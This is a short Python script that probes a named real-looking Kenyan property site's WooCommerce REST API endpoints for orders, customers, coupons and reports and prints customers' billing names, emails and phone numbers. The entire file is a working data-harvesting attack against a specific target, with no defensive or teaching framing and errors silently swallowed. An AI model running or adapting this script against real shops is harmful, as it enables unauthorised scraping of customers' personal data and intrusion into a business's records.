#!/usr/bin/env python3
"""
Extract WooCommerce data (if installed)
"""

import requests
import json
import base64

class WooCommerceExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        
    def extract_orders(self):
        """Extract WooCommerce orders"""
        
        # WooCommerce REST API endpoints
        wc_endpoints = [
            f"{self.base_url}/wp-json/wc/v3/orders",
            f"{self.base_url}/wp-json/wc/v2/orders",
            f"{self.base_url}/wp-json/wc/v3/customers",
            f"{self.base_url}/wp-json/wc/v3/products",
            f"{self.base_url}/wp-json/wc/v3/coupons",
            f"{self.base_url}/wp-json/wc/v3/reports/orders",
        ]
        
        orders = []
        
        for endpoint in wc_endpoints:
            try:
                response = self.session.get(endpoint, timeout=5)
                if response.status_code == 200:
                    data = response.json()
                    orders.extend(data)
                    print(f"[+] WooCommerce data found: {endpoint}")
                    print(f"    Records: {len(data)}")
                    
                    # Extract sensitive data
                    if isinstance(data, list):
                        for item in data[:3]:
                            if 'billing' in item:
                                billing = item['billing']
                                print(f"    Billing: {billing.get('first_name', '')} {billing.get('last_name', '')}")
                                print(f"    Email: {billing.get('email', 'Unknown')}")
                                print(f"    Phone: {billing.get('phone', 'Unknown')}")
                                
            except Exception as e:
                pass
        
        return orders

# Execute extraction
extractor = WooCommerceExtractor("https://www.tysons.co.ke/properties")
orders = extractor.extract_orders()

print(f"\n[+] Total Orders Found: {len(orders)}")
